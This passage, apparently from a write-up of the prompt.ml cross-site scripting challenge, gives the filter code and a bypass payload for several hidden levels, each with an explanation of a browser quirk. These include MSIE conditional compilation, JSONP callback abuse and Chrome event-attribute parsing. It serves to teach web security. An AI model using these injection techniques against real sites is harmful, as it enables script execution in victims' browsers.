a,l,d,i,s,t,r,i,b,u,t,i,o,n,o,f,l,e,t,t,e,r,s,a,s,o,p,p,o,s,e,d,t,o,u,s,i,n,g,C,o,n,t,e,n,t,h,e,r,e,c,o,n,t,e,n,t,h,e,r,e,m,a,k,i,n,g,i,t,l,o,o,k,l,i,k,e,r,e,a,d,a,b,l,e,E,n,g,l,i,s,h,M,a,n,y,d,e,s,k,t,o,p,p,u,b,l,i,s,h,i,n,g,p,a,c,k,a,g,e,s,a,n,d,w,e,b,p,a,g,e,e,d,i,t,o,r,s,n,o,w,u,s,e,L,o,r,e,m,I,p,s,u,m,a,s,t,h,e,i,r,d,e,f,a,u,l,t,m,o,d,e,l,t,e,x,t,a,n,d,a,s,e,a,r,c,h,f,o,r,l,o,r,e,m,i,p,s,u,m,w,i,l,l,u,n,c,o,v,e,r,m,a,n,y,w,e,b,s,i,t,e,s,s,t,i,l,l,i,n,t,h,e,i,r,i,n,f,a,n,c,y,V,a,r,i,o,u,s,v,e,r,s,i,o,n,s,h,a,v,e,e,v,o,l,v,e,d,o,v,e,r,t,h,e,y,e,a,r,s,s,o,m,e,t,i,m,e,s,b,y,a,c,c,i,d,e,n,t,s,o,m,e,t,i,m,e,s,o,n,p,u,r,p,o,s,e,i,n,j,e,c,t,e,d,h,u,m,o,u,r,a,n,d,t,h,e,l,i,k,e,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_,_)$&prompt(1)
```

### Background Info
The maximum length of the `window.history` object is limited to **50** and cannot be increased. So, in no way can this be used for this challenge. The key feature to solve the challenge, the so called *Function Hoisting* is explained here: 

http://elegantcode.com/2011/03/24/basic-javascript-part-12-function-hoisting/. 

Despite other browsers' behaviors, Firefox doesn't "hoist" function declarations in blocks. This behaviour is explained here: 

http://statichtml.com/2011/spidermonkey-function-hoisting.html. 

[history API]: http://www.whatwg.org/specs/web-apps/current-work/multipage/history.html

» [Top](#index)

## [Hidden Level -2]
Oh, no - another code-puzzle, where we have to wiggle our payload around an existing structure and use comments and other things to get the alert to pop. Or is it? Whatever you might try here - it never really seems to fit! The few characters the script grants us here don't really allow for an attack. It just doesn't fit. 

### Code
```javascript
function escape(input) {
    // Christmas special edition!
    // Ho ho ho these characters are in Santa's naughty list
    input = input.replace(/[!*`]/g, '');
    // pass in your wishes like pets#toys#half-life3...
    var segments = input.split('#');

    return segments.map(function(title, index) {
        // Don't be greedy! Each present can only contain 20 characters
        return '<p class="present" title="' + title.slice(0, 20) + '"></p>';
    }).join('\n');
}    
```

### Solution
```html
"><script>@if(0)#@end;prompt(1)@if(0)#@end</script>
```
### Background Info
What the... what is this? 

Well - if you have spent some time studying MSIE and its quirks and peculiarities, you might have stumbled around a feature called "Conditional Compilation" or `@cc_on`. With this feature, you can tell MSIE (at least when loading the page in an older document mode), that there might be certain types of code blocks, that invoke an entirely different parser inside a JavaScript block.

This parser follows its own rules and allows, to wrap around completely invalid code blocks without throwing any syntax errors. There is few to no other features in the JavaScript works that allow to do the same. And guess what, this feature is needed here to make this challenge pop.  

Have a look at the following links to get started on conditional compilation:

* https://msdn.microsoft.com/en-us/library/8ka90k2e%28v=vs.94%29.aspx
* https://msdn.microsoft.com/en-us/library/58dz2w55%28v=vs.94%29.aspx

The second link will even tell you, why we don't have to use `@cc_on` here but jump on board with simple and plain `@if`. MSIE, we will miss you!

» [Top](#index)

## [Hidden Level -3]
Another hidden level! Here, we are able to influence two different contexts with one single injection. One is an API call sent over to the folks at Twitter, the other one is a string concatenation into a HTML element. We cannot seem to inject new parameters - and we definitely cannot break the HTML and create new elements. Bummer. 

### Code
```javascript
function escape(input) {
    // I iz fabulous cat
    // cat hatez dem charz
    var query = input.replace(/[&#>]/g, '');
    var script = document.createElement('script');
    // find me on Twttr
    script.src = 'https://cdn.syndication.twitter.com/widgets/tweetbutton/count.json?url=' + query + '&callback=swag';
    return '<input name="query" type="hidden" value="' + query + '">' +
        script.outerHTML;
}   
```

### Solution
```html
"onclick=prompt(1) id="a";callback=a.click;
```
### Background Info
In this challenge, the successful attack made use of a "misunderstanding" between the filtering script and the actual API. The script tried to oppress usage of characters allowing for a break-out or a change in API parameters. But we could bypass that by using `;` instead of `&`. Then, we simply inject a click-handler that would listen and wait for the API to actually fire the event - and hence execute the desired `prompt`.

Note, that the API changed recently so the PoC doesn't work any much longer. Still, bugs like that are not as uncommon as it seems! You might want to read up on an attack called SOME (or, as some call it, Reverse Clickjacking).

» [Top](#index)

## [Hidden Level -4]
This level poses a seemingly impossible challenge, a challenge, that can often be found in real-life injections as well. And a challenge, that seems related to the hidden level "-1". We can inject into an existing `onload` event attribute, but we cannot escape the attribute and create new attributes. 

Prior to our injection, other code needs to be executed. Code, that produces an error and therefore blocks our own injection. And now what?

### Code
```javascript
function escape(input) {
    // You know the rules and so do I
    input = input.replace(/"/g, '');

    return '<body onload="think.out.of.the.box(' + input + ')">';
} 
```

### Solution
```javascript
)},{0:prompt(1
```

### Background Info
The solution seems nonsensical and appears to be broken JavaScript. If we take the solution and combine it with the existing challenge code, it doesn't get better. Let's have a look:

```javascript
return '<body onload="think.out.of.the.box()},{0:prompt(1)">'; 
```

That shouldn't work, right? And correct, it shouldn't and doesn't. But it did! In the past, browsers often exposed strange and quirky behaviours when parsing the content of event attributes and putting them into an actual execution context. Chrome for example parsed the content of the attribute and concatenated it into a string of JavaScript, executed several layers "below the DOM", in the browser core.

What the solution does is simply making use of that fact. It considers the code in the browser core and wraps itself around the internal calls in just the way, that the result is valid code after all, that gets executed. The implementation changed several times, so the solution might work for some older versions of Chrome, while for others, a different vector would be needed. 

After some time, the Chromium team fixed the problem - and nowadays, those kinds of injections are believed to be dead.

[Level 0]: http://prompt.ml/0
[Level 1]: http://prompt.ml/1
[Level 2]: http://prompt.ml/2
[Level 3]: http://prompt.ml/3
[Level 4]: http://prompt.ml/4
[Level 5]: http://prompt.ml/5
[Level 6]: http://prompt.ml/6
[Level 7]: http://prompt.ml/7
[Level 8]: http://prompt.ml/8
[Level 9]: http://prompt.ml/9
[Level 10]: http://prompt.ml/10
[Level 11]: http://prompt.ml/11
[Level 12]: http://prompt.ml/12
[Level 13]: http://prompt.ml/13
[Level 14]: http://prompt.ml/14
[Level 15]: http://prompt.ml/15
[Hidden Level -1]: http://prompt.ml/-1
[Hidden Level -2]: http://prompt.ml/-2
[Hidden Level -3]: http://prompt.ml/-3
[Hidden Level -4]: http://prompt.ml/-4